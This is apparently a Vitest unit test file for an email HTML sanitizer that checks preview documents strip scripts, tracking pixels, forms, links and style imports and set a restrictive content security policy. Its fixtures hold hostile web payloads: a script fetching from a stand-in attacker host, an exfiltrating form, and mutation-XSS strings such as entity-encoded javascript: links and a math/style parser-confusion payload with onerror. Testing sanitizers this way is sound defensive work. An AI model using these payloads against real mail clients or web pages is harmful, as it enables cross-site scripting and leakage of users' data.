import { describe, expect, it } from "vitest";
import { buildSafePreviewDocument, sanitizeEmailDocument, sanitizeEmailBody } from "../shared/htmlSafety";
const hostile = `<script>fetch('https://preview-attacker.test/script')</script><form action="https://preview-attacker.test/form"><input name="secret"><button>Send</button></form><a href="https://preview-attacker.test/navigate" target="_self" ping="https://preview-attacker.test/ping">Self</a><a href="/api/private-data" target="_top">Private</a><a href="mailto:preview@example.test">Email</a><a href="#same-document">Fragment</a><img src="https://preview-attacker.test/pixel"><img src="/api/private-image"><iframe src="https://preview-attacker.test/frame"></iframe><meta http-equiv="refresh" content="0;url=https://preview-attacker.test/refresh"><link rel="stylesheet" href="https://preview-attacker.test/style"><style>@import 'https://preview-attacker.test/css';</style><p style="background-image:url(https://preview-attacker.test/css-image)">Hola familias / Hello families</p><svg><a xlink:href="https://preview-attacker.test/svg">SVG</a></svg>`;
describe("AUTH-06 hostile synthetic preview boundary (unit evidence, not a browser network certification)", () => {
  it("removes fetch-capable resources AND navigable preview links", () => {
    const preview = buildSafePreviewDocument(hostile, '</title><img src="https://preview-attacker.test/subject">');
    expect(preview).not.toMatch(/<(?:script|img|form|input|button|iframe|link|svg|math|object|embed|video|audio)\b/i);
    expect(preview).not.toMatch(/<[a-z][^>]*\s(?:href|src|srcset|ping|action|formaction|on\w+)\s*=/i);
    expect(preview).not.toContain("preview-attacker.test/navigate");
    expect(preview).toContain("default-src 'none'"); expect(preview).toContain("img-src 'none'"); expect(preview).toContain("base-uri 'none'"); expect(preview).toContain("form-action 'none'");
    expect(preview).toContain("Hola familias / Hello families");
  });
  it("keeps legitimate hyperlinks and approved images in outgoing mail, without rewriting stored draft", () => {
    const outgoing = sanitizeEmailDocument(hostile);
    expect(outgoing).toContain('href="https://preview-attacker.test/navigate"'); expect(outgoing).toContain('src="https://preview-attacker.test/pixel"');
    expect(hostile).toContain("<script>");
    expect(sanitizeEmailBody('<p><strong>Inscripción</strong> / Enrollment</p><a href="/apply">Apply</a>', true)).toContain("<strong>Inscripción</strong>");
  });
  it.each(['<a href="jav&#x61;script:alert(1)">X</a>', '<a href="&#x68;ttps://preview-attacker.test/entity" target="_blank">X</a>', '<math><mtext><table><mglyph><style><!--</style><img title="--><img src=x onerror=alert(1)>">', '<svg><foreignObject><a href="/api/private">X</a></foreignObject></svg>'])("does not resurrect resource attributes on hostile parser repair: %s", body => {
    const once = sanitizeEmailBody(body, true), twice = sanitizeEmailBody(once, true);
    for (const html of [once, twice]) expect(html).not.toMatch(/<(?:img|svg|math|script)\b|\s(?:href|src|on\w+)\s*=/i);
  });
});
